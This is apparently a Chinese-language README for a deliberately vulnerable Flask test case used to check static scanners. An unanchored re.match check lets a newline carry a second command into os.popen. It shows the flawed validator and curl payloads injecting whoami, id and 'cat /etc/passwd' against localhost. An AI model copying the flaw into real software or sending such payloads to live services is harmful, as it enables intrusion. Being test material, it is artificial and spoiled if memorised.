# Command Injection Test Case 04 - os.popen Regex Bypass (No $ Anchor)

## 漏洞描述
本测试用例展示了通过正则表达式缺少末尾锚点 `$` 导致的命令注入绕过漏洞。`re.match()` 仅检查字符串前缀，攻击者可在合法路径后追加换行符 `\n` 和任意命令来绕过验证。

## 架构
- **入口点**: `app.py` - Flask API端点
- **控制器**: `routes/backup.py` - 处理备份操作
- **服务层**: `services/backup.py` - 执行系统命令 **(SINK点)**
- **模型层**: `models/backup_log.py` - 操作日志
- **工具类**: `utils/path_validator.py` - 不完整的路径验证 **(BYPASS点)**

## 数据流
```
HTTP Request (source_dir parameter)
    ↓
app.py:backup_directory() [SOURCE]
    ↓
BackupController.create_backup() [PROPAGATION]
    ↓
PathValidator.validate_path() [INCOMPLETE DEFENSE - 无$锚点]
    ↓
BackupService.backup_directory() [SINK - COMMAND INJECTION]
    ↓
os.popen(f"tar -czf {backup_name} {source_dir}") [OS COMMAND EXECUTION]
```

## 漏洞点

### 不完整的正则验证 (`utils/path_validator.py:18-23`)

**问题代码**:
```python
# VULNERABILITY: Missing $ anchor at end of pattern
if not re.match(r'^[a-zA-Z0-9_./ -]+', path):
    return False, "Path contains invalid characters"
```

**`re.match` 行为**:
- `re.match()` 从字符串开头匹配，但不要求匹配到字符串末尾
- 模式 `r'^[a-zA-Z0-9_./ -]+'` 只验证前缀
- `/safe/path\nwhoami` 中的 `/safe/path` 部分匹配成功，`\nwhoami` 被忽略

**正确写法应为**:
```python
# 需要添加 $ 或使用 re.fullmatch()
if not re.match(r'^[a-zA-Z0-9_./ -]+$', path):
```

### os.popen SINK (`services/backup.py:19-27`)

```python
command = f"tar -czf {backup_name} {source_dir}"
pipe = os.popen(command)
```

## 绕过方法

`re.match` 对 `/safe/path\nwhoami` 的匹配过程：
- 模式 `^[a-zA-Z0-9_./ -]+` 匹配 `/safe/path`（前缀）
- `\n` 不在字符集中，匹配停止，但 `re.match` 已返回成功（找到了匹配）
- 验证通过，`\n` 传递到 `os.popen`，作为命令分隔符执行第二条命令

## 攻击示例

```bash
# 换行符注入绕过正则
curl -X POST http://localhost:5009/api/files/backup \
  -H "Content-Type: application/json" \
  -d "{\"source_dir\": \"/safe/path\\nwhoami\", \"backup_name\": \"backup.tar.gz\"}"

# 读取敏感文件
curl -X POST http://localhost:5009/api/files/backup \
  -H "Content-Type: application/json" \
  -d "{\"source_dir\": \"/safe/path\\ncat /etc/passwd\", \"backup_name\": \"backup.tar.gz\"}"

# 执行任意命令
curl -X POST http://localhost:5009/api/files/backup \
  -H "Content-Type: application/json" \
  -d "{\"source_dir\": \"/safe/path\\nid\", \"backup_name\": \"backup.tar.gz\"}"
```

## 与02用例防护方式的区别

| 用例 | 防护机制 | 绕过方式 |
|------|---------|---------|
| 02 | 字符黑名单（删除 `;`,`\|`,`&`,`\n`,`\r`） | 反引号、`$()` |
| 04 | 正则白名单（`re.match` 无 `$` 锚点） | 换行符 `\n` 前缀绕过 |

## 测试方法
```bash
# 测试1: 验证正常功能
curl -X POST http://localhost:5009/api/files/backup \
  -H "Content-Type: application/json" \
  -d '{"source_dir": "/safe/data", "backup_name": "test.tar.gz"}'

# 测试2: 正常路径中的无效字符被拦截
curl -X POST http://localhost:5009/api/files/backup \
  -H "Content-Type: application/json" \
  -d '{"source_dir": "/safe/data;whoami", "backup_name": "test.tar.gz"}'

# 测试3: 换行符绕过正则验证
curl -X POST http://localhost:5009/api/files/backup \
  -H "Content-Type: application/json" \
  -d "{\"source_dir\": \"/safe/path\\nwhoami\", \"backup_name\": \"backup.tar.gz\"}"
```

## 预期检测
静态扫描工具应该检测到:
- `re.match()` 使用的正则表达式缺少 `$` 末尾锚点
- `os.popen()` 使用用户输入执行 shell 命令
- 验证层和执行层之间的不一致性
